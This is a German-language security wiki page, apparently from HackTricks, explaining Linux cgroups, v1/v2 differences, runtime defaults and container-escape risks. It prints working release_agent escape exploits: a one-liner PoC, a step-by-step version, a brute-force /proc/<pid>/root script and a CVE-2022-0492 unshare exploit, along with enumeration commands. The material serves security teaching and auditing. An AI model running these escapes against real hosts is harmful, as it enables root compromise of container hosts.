# <span class="translation-source-anchor" id="cgroups"></span>Kontrollgruppen

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Überblick

Linux-**Control Groups** sind ein Kernelmechanismus, mit dem Prozesse zur Abrechnung, Begrenzung, Priorisierung und Durchsetzung von Richtlinien gruppiert werden. Während es bei Namespaces hauptsächlich darum geht, die Sicht auf Ressourcen zu isolieren, geht es bei cgroups vor allem darum, **wie viele** dieser Ressourcen eine Gruppe von Prozessen verbrauchen darf und in manchen Fällen auch darum, mit **welchen Ressourcenklassen** sie überhaupt interagieren kann. Container sind ständig auf cgroups angewiesen, auch wenn Nutzer sie nie direkt betrachten, denn nahezu jede moderne Laufzeitumgebung benötigt eine Möglichkeit, dem Kernel mitzuteilen: „Diese Prozesse gehören zu dieser Arbeitslast, und für sie gelten diese Ressourcenregeln“.

Deshalb ordnen Container-Engines jeden neuen Container in einen eigenen cgroup-Unterbaum ein. Sobald sich der Prozessbaum darin befindet, kann die Laufzeitumgebung den Speicher begrenzen, die Anzahl der PIDs beschränken, die CPU-Nutzung gewichten, die Ein-/Ausgabe regulieren und den Gerätezugriff einschränken. In einer Produktionsumgebung ist dies sowohl für die Sicherheit bei der Nutzung durch mehrere Mandanten als auch für eine grundlegende Betriebshygiene unerlässlich. Ein Container ohne wirksame Ressourcenbeschränkungen kann möglicherweise den Speicher erschöpfen, das System mit Prozessen überfluten oder CPU und Ein-/Ausgabe so stark beanspruchen, dass der Host oder benachbarte Arbeitslasten instabil werden.

Aus Sicherheitssicht sind cgroups aus zwei unterschiedlichen Gründen wichtig. Erstens ermöglichen fehlende oder unzureichende Ressourcenbeschränkungen einfache Denial-of-Service-Angriffe. Zweitens haben manche cgroup-Funktionen, insbesondere in älteren **cgroup-v1** -Konfigurationen, in der Vergangenheit leistungsstarke Ausbruchsmöglichkeiten geschaffen, wenn sie innerhalb eines Containers beschreibbar waren.

## v1 vs. v2

Es gibt zwei wichtige cgroup-Modelle, die in der Praxis verwendet werden. **cgroup v1** bietet mehrere Controller-Hierarchien, und ältere Exploit-Berichte drehen sich häufig um die ungewöhnliche und mitunter allzu mächtige Semantik, die dort verfügbar ist. **cgroup v2** führt eine stärker vereinheitlichte Hierarchie und generell ein klareres Verhalten ein. Moderne Distributionen bevorzugen zunehmend cgroup v2, doch es gibt weiterhin gemischte und veraltete Umgebungen. Daher sind beide Modelle bei der Untersuchung realer Systeme nach wie vor relevant.

Der Unterschied ist wichtig, weil einige der bekanntesten Geschichten über Container-Ausbrüche, etwa der Missbrauch von **`release_agent`** in cgroup v1, ganz spezifisch mit dem Verhalten älterer cgroups zusammenhängen. Wer in einem Blog von einem cgroup-Exploit liest und ihn anschließend blind auf ein modernes System anwendet, das ausschließlich cgroup v2 nutzt, wird wahrscheinlich falsch einschätzen, was auf dem Zielsystem tatsächlich möglich ist.

Bei Missbrauch des Namespace-Eintritts von cgroup v2 mit einem geerbten Migrationsdeskriptor siehe [cgroup-Namespace](namespaces/cgroup-namespace.md#inherited-cgroup-v2-migration-descriptors).

## <span class="translation-source-anchor" id="inspection"></span>Untersuchen

Am schnellsten lässt sich feststellen, wo sich die aktuelle Shell befindet:

```bash
cat /proc/self/cgroup
findmnt -T /sys/fs/cgroup
```

Die Datei `/proc/self/cgroup` zeigt die cgroup-Pfade an, die dem aktuellen Prozess zugeordnet sind. Auf einem modernen Host mit cgroup v2 wird häufig ein einheitlicher Eintrag angezeigt. Auf älteren oder hybriden Hosts können mehrere Controller-Pfade von v1 angezeigt werden. Sobald der Pfad bekannt ist, können Sie die entsprechenden Dateien unter `/sys/fs/cgroup` untersuchen, um die Beschränkungen und die aktuelle Auslastung zu sehen.

Auf einem cgroup-v2-Host sind die folgenden Befehle hilfreich:

```bash
ls -l /sys/fs/cgroup
cat /sys/fs/cgroup/cgroup.controllers
cat /sys/fs/cgroup/cgroup.subtree_control
```

Diese Dateien zeigen, welche Controller vorhanden sind und welche an untergeordnete cgroups delegiert wurden. Dieses Delegationsmodell ist in Rootless- und systemd-verwalteten Umgebungen wichtig, in denen die Laufzeitumgebung möglicherweise nur die Teilmenge der cgroup-Funktionen steuern kann, die von der übergeordneten Hierarchie tatsächlich delegiert wurde.

## <span class="translation-source-anchor" id="lab"></span>Praktische Übung

Eine Möglichkeit, cgroups in der Praxis zu beobachten, besteht darin, einen Container mit begrenztem Speicher auszuführen:

```bash
docker run --rm -it --memory=256m debian:stable-slim bash
cat /proc/self/cgroup
cat /sys/fs/cgroup/memory.max 2>/dev/null || cat /sys/fs/cgroup/memory.limit_in_bytes 2>/dev/null
```

Du kannst auch einen Container mit begrenzter PID-Anzahl ausprobieren:

```bash
docker run --rm -it --pids-limit=64 debian:stable-slim bash
cat /sys/fs/cgroup/pids.max 2>/dev/null
```

Diese Beispiele sind hilfreich, weil sie den Zusammenhang zwischen dem Laufzeitparameter und der Kernel-Dateischnittstelle verdeutlichen. Die Laufzeitumgebung setzt die Regel nicht auf magische Weise durch; sie schreibt die relevanten cgroup-Einstellungen und überlässt es dann dem Kernel, sie für den Prozessbaum durchzusetzen.

## <span class="translation-source-anchor" id="runtime-usage"></span>Verwendung in Laufzeitumgebungen

Docker, Podman, containerd und CRI-O verwenden cgroups alle im Rahmen ihres normalen Betriebs. Die Unterschiede liegen in der Regel nicht darin, ob sie cgroups verwenden, sondern darin, **welche Standardeinstellungen sie wählen**, **wie sie mit systemd interagieren**, **wie die Delegierung im Rootless-Betrieb funktioniert** und **wie viel der Konfiguration auf Engine-Ebene statt auf Orchestrierungsebene gesteuert wird**.

In Kubernetes werden Ressourcenanforderungen und -limits letztlich in cgroup-Konfigurationen auf dem Knoten umgesetzt. Der Weg vom Pod-YAML bis zur Durchsetzung durch den Kernel führt über den kubelet, die CRI-Laufzeitumgebung und die OCI-Laufzeitumgebung. cgroups bleiben jedoch der Kernelmechanismus, der die Regel schließlich durchsetzt. Auch in Incus-/LXC-Umgebungen werden cgroups intensiv genutzt, insbesondere weil Systemcontainer oft einen umfangreicheren Prozessbaum und höhere betriebliche Erwartungen wie bei virtuellen Maschinen mit sich bringen.

## <span class="translation-source-anchor" id="misconfigurations-and-breakouts"></span>Fehlkonfigurationen und Ausbrüche

Die klassische Sicherheitsproblematik bei cgroups betrifft den beschreibbaren Mechanismus **`release_agent` von cgroup v1** . Wenn ein Angreifer in diesem Modell in die richtigen cgroup-Dateien schreiben, `notify_on_release` aktivieren und den in `release_agent` gespeicherten Pfad kontrollieren konnte, konnte der Kernel beim Leeren der cgroup letztlich einen vom Angreifer gewählten Pfad in den anfänglichen Namespaces des Hosts ausführen. Deshalb legen ältere Berichte so viel Wert auf die Schreibbarkeit von cgroup-Controllern, Mount-Optionen sowie auf Bedingungen bezüglich Namespaces und Capabilities.

Auch wenn `release_agent` nicht verfügbar ist, sind Fehler bei cgroups weiterhin relevant. Zu weitreichender Gerätezugriff kann dazu führen, dass Hostgeräte aus dem Container erreichbar sind. Fehlende Speicher- und PID-Limits können aus einer einfachen Codeausführung einen DoS-Angriff auf den Host machen. Eine unzureichende cgroup-Delegierung in Rootless-Szenarien kann Verteidiger außerdem zu der falschen Annahme verleiten, dass eine Einschränkung besteht, obwohl die Laufzeitumgebung sie gar nicht anwenden konnte.

### <span class="translation-source-anchor" id="release_agent-background"></span>Hintergrund zu `release_agent`

Die Technik mit `release_agent` gilt nur für **cgroup v1**. Die Grundidee ist, dass der Kernel das Programm ausführt, dessen Pfad in `release_agent` gespeichert ist, wenn der letzte Prozess in einer cgroup beendet wird und `notify_on_release=1` gesetzt ist. Diese Ausführung findet in den **anfänglichen Namespaces auf dem Host** statt. Dadurch wird ein beschreibbares `release_agent` zu einem Mittel für den Ausbruch aus einem Container.

Damit die Technik funktioniert, benötigt der Angreifer im Allgemeinen:

- eine beschreibbare **cgroup-v1** -Hierarchie
- die Möglichkeit, eine untergeordnete cgroup zu erstellen oder zu verwenden
- die Möglichkeit, `notify_on_release` festzulegen
- die Möglichkeit, einen Pfad in `release_agent` zu schreiben
- einen Pfad, der aus Sicht des Hosts auf eine ausführbare Datei verweist

### <span class="translation-source-anchor" id="classic-poc"></span>Klassischer PoC

Der historische PoC in einer einzigen Zeile lautet:<sup>[[1]](#references)</sup>

```bash
d=$(dirname $(ls -x /s*/fs/c*/*/r* | head -n1))
mkdir -p "$d/w"
echo 1 > "$d/w/notify_on_release"
t=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
touch /o
echo "$t/c" > "$d/release_agent"
cat <<'EOF' > /c
#!/bin/sh
ps aux > "$t/o"
EOF
chmod +x /c
sh -c "echo 0 > $d/w/cgroup.procs"
sleep 1
cat /o
```

Dieser PoC schreibt einen Payload-Pfad in `release_agent`, löst die Freigabe der cgroup aus und liest anschließend die Ausgabedatei zurück, die auf dem Host erstellt wurde.

### <span class="translation-source-anchor" id="readable-walk-through"></span>Schrittweise Erklärung

Dieselbe Idee lässt sich leichter verstehen, wenn man sie in Schritte aufteilt.<sup>[[1]](#references)</sup>

1. Eine beschreibbare cgroup erstellen und vorbereiten:

```bash
mkdir /tmp/cgrp
mount -t cgroup -o rdma cgroup /tmp/cgrp    # or memory if available in v1
mkdir /tmp/cgrp/x
echo 1 > /tmp/cgrp/x/notify_on_release
```

2. Den Host-Pfad ermitteln, der dem Container-Dateisystem entspricht:

```bash
host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$host_path/cmd" > /tmp/cgrp/release_agent
```

3. Einen Payload ablegen, der über den Host-Pfad sichtbar ist:

```bash
cat <<'EOF' > /cmd
#!/bin/sh
ps aux > /output
EOF
chmod +x /cmd
```

4. Die Ausführung auslösen, indem die cgroup geleert wird:

```bash
sh -c "echo $$ > /tmp/cgrp/x/cgroup.procs"
sleep 1
cat /output
```

Dadurch wird der Payload auf dem Host mit den Root-Rechten des Hosts ausgeführt. Bei einem echten Exploit schreibt der Payload üblicherweise eine Beweisdatei, startet eine Reverse Shell oder verändert den Zustand des Hosts.

### <span class="translation-source-anchor" id="relative-path-variant-using-procpidroot"></span>Variante mit relativem Pfad und `/proc/<pid>/root`

In manchen Umgebungen ist der Host-Pfad zum Container-Dateisystem nicht offensichtlich oder wird vom Storage-Treiber verborgen. In diesem Fall lässt sich der Payload-Pfad über `/proc/<pid>/root/...` angeben, wobei `<pid>` eine Host-PID ist, die zu einem Prozess im aktuellen Container gehört. Darauf basiert die Variante mit Brute-Force-Suche nach einem relativen Pfad:<sup>[[2]](#references)</sup>

```bash
#!/bin/sh

OUTPUT_DIR="/"
MAX_PID=65535
CGROUP_NAME="xyx"
CGROUP_MOUNT="/tmp/cgrp"
PAYLOAD_NAME="${CGROUP_NAME}_payload.sh"
PAYLOAD_PATH="${OUTPUT_DIR}/${PAYLOAD_NAME}"
OUTPUT_NAME="${CGROUP_NAME}_payload.out"
OUTPUT_PATH="${OUTPUT_DIR}/${OUTPUT_NAME}"

sleep 10000 &

cat > ${PAYLOAD_PATH} << __EOF__
#!/bin/sh
OUTPATH=\$(dirname \$0)/${OUTPUT_NAME}
ps -eaf > \${OUTPATH} 2>&1
__EOF__

chmod a+x ${PAYLOAD_PATH}

mkdir ${CGROUP_MOUNT}
mount -t cgroup -o memory cgroup ${CGROUP_MOUNT}
mkdir ${CGROUP_MOUNT}/${CGROUP_NAME}
echo 1 > ${CGROUP_MOUNT}/${CGROUP_NAME}/notify_on_release

TPID=1
while [ ! -f ${OUTPUT_PATH} ]
do
  if [ $((${TPID} % 100)) -eq 0 ]
  then
    echo "Checking pid ${TPID}"
    if [ ${TPID} -gt ${MAX_PID} ]
    then
      echo "Exiting at ${MAX_PID}"
      exit 1
    fi
  fi
  echo "/proc/${TPID}/root${PAYLOAD_PATH}" > ${CGROUP_MOUNT}/release_agent
  sh -c "echo \$\$ > ${CGROUP_MOUNT}/${CGROUP_NAME}/cgroup.procs"
  TPID=$((${TPID} + 1))
done

sleep 1
cat ${OUTPUT_PATH}
```

Der entscheidende Kniff dabei ist nicht die Brute-Force-Suche selbst, sondern die Pfadform: `/proc/<pid>/root/...` ermöglicht es dem Kernel, eine Datei im Container-Dateisystem aus dem Host-Namespace heraus aufzulösen, selbst wenn der direkte Host-Speicherpfad im Voraus nicht bekannt ist.

### <span class="translation-source-anchor" id="cve-2022-0492-variant"></span>Variante CVE-2022-0492

Im Jahr 2022 zeigte CVE-2022-0492, dass beim Schreiben in `release_agent` unter cgroup v1 nicht korrekt geprüft wurde, ob `CAP_SYS_ADMIN` im **initialen** User-Namespace vorlag. Dadurch war die Technik auf anfälligen Kerneln deutlich einfacher nutzbar, denn ein Containerprozess, der eine cgroup-Hierarchie einbinden konnte, konnte `release_agent` beschreiben, ohne im User-Namespace des Hosts bereits privilegiert zu sein.<sup>[[3]](#references)</sup>

Minimale Ausnutzung:

```bash
apk add --no-cache util-linux
unshare -UrCm sh -c '
  mkdir /tmp/c
  mount -t cgroup -o memory none /tmp/c
  echo 1 > /tmp/c/notify_on_release
  echo /proc/self/exe > /tmp/c/release_agent
  (sleep 1; echo 0 > /tmp/c/cgroup.procs) &
  while true; do sleep 1; done
'
```

Auf einem verwundbaren Kernel führt der Host `/proc/self/exe` mit Root-Rechten des Hosts aus.

Um das praktisch auszunutzen, prüfe zuerst, ob die Umgebung noch beschreibbare cgroup-v1-Pfade oder gefährliche Gerätezugriffe ermöglicht:

```bash
mount | grep cgroup
find /sys/fs/cgroup -maxdepth 3 -name release_agent 2>/dev/null -exec ls -l {} \;
find /sys/fs/cgroup -maxdepth 3 -writable 2>/dev/null | head -n 50
ls -l /dev | head -n 50
```

Wenn `release_agent` vorhanden und beschreibbar ist, bist du bereits im Bereich klassischer Container-Ausbrüche:

```bash
find /sys/fs/cgroup -maxdepth 3 -name notify_on_release 2>/dev/null
find /sys/fs/cgroup -maxdepth 3 -name cgroup.procs 2>/dev/null | head
```

Wenn sich über den cgroup-Pfad selbst kein Ausbruch erzielen lässt, besteht der nächste praktische Ansatz oft in einem Denial-of-Service-Angriff oder in der Erkundung:

```bash
cat /sys/fs/cgroup/pids.max 2>/dev/null
cat /sys/fs/cgroup/memory.max 2>/dev/null
cat /sys/fs/cgroup/cpu.max 2>/dev/null
```

Mit diesen Befehlen lässt sich schnell feststellen, ob der Workload Fork-Bomben ausführen, aggressiv Speicher verbrauchen oder eine beschreibbare Schnittstelle für alte cgroups missbrauchen kann.

## <span class="translation-source-anchor" id="checks"></span>Prüfungen

Bei der Untersuchung eines Ziels sollen die cgroup-Prüfungen zeigen, welches cgroup-Modell verwendet wird, ob der Container beschreibbare Controller-Pfade sieht und ob alte Ausbruchstechniken wie `release_agent` überhaupt relevant sind.

```bash
cat /proc/self/cgroup                                      # Current process cgroup placement
mount | grep cgroup                                        # cgroup v1/v2 mounts and mount options
find /sys/fs/cgroup -maxdepth 3 -name release_agent 2>/dev/null   # Legacy v1 breakout primitive
cat /proc/1/cgroup                                         # Compare with PID 1 / host-side process layout
```

Das ist hier interessant:

- Wenn `mount | grep cgroup` **cgroup v1** anzeigt, sind ältere Berichte zu Container-Ausbrüchen relevanter.
- Wenn `release_agent` vorhanden und erreichbar ist, lohnt sich sofort eine genauere Untersuchung.
- Wenn die sichtbare cgroup-Hierarchie beschreibbar ist und der Container außerdem über weitreichende Capabilities verfügt, sollte die Umgebung deutlich genauer untersucht werden.

Wenn du **cgroup v1** und beschreibbare Controller-Einhängungen entdeckst und der Container außerdem über weitreichende Capabilities oder nur schwachen Schutz durch seccomp/AppArmor verfügt, verdient diese Kombination besondere Aufmerksamkeit. cgroups werden oft als langweiliges Thema der Ressourcenverwaltung betrachtet. Historisch waren sie jedoch Teil einiger der lehrreichsten Ketten von Container-Ausbrüchen – gerade weil die Grenze zwischen „Ressourcensteuerung“ und „Einfluss auf den Host“ nicht immer so klar war, wie man annahm.

## <span class="translation-source-anchor" id="runtime-defaults"></span>Standardwerte der Laufzeitumgebung

| Laufzeitumgebung / Plattform | Standardzustand | Standardverhalten | Häufige manuelle Abschwächungen |
| --- | --- | --- | --- |
| Docker Engine | Standardmäßig aktiviert | Container werden automatisch cgroups zugeordnet; Ressourcenlimits sind optional und müssen andernfalls mit Flags festgelegt werden. | Weglassen von `--memory`, `--pids-limit`, `--cpus`, `--blkio-weight`; `--device`; `--privileged` |
| Podman | Standardmäßig aktiviert | `--cgroups=enabled` ist die Standardeinstellung; die Standardkonfiguration des cgroup-Namespace variiert je nach cgroup-Version (`private` bei cgroup v2, `host` bei einigen cgroup-v1-Konfigurationen) | `--cgroups=disabled`, `--cgroupns=host`, gelockerter Gerätezugriff, `--privileged` |
| Kubernetes | Standardmäßig über die Laufzeitumgebung aktiviert | Pods und Container werden von der Laufzeitumgebung des Knotens in cgroups eingeordnet; eine fein abgestufte Ressourcensteuerung hängt von `resources.requests` / `resources.limits` ab | Weglassen von Ressourcenanforderungen/-limits, privilegierter Gerätezugriff, Fehlkonfiguration der Laufzeitumgebung auf Host-Ebene |
| containerd / CRI-O | Standardmäßig aktiviert | cgroups sind Teil der regulären Lebenszyklusverwaltung | direkte Laufzeitkonfigurationen, die Gerätesteuerungen lockern oder schreibbare cgroup-v1-Schnittstellen aus älteren Versionen offenlegen |

Der wichtige Unterschied ist, dass die **Existenz von cgroups** normalerweise Standard ist, während **nützliche Ressourcenbeschränkungen** oft optional sind, sofern sie nicht ausdrücklich konfiguriert werden.



## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Docker-Container-Ausbrüche verstehen](https://blog.trailofbits.com/2019/07/19/understanding-docker-container-escapes/)
- [2] [Ausbruch aus privilegierten Containern – Control Groups release_agent](https://blog.ajxchapman.com/posts/2020/11/19/privileged-container-escape.html)
- [3] [Neue Linux-Sicherheitslücke CVE-2022-0492 in Cgroups: Können Container ausbrechen?](https://unit42.paloaltonetworks.com/cve-2022-0492-cgroups/)
{{#include ../../../../banners/hacktricks-training.md}}
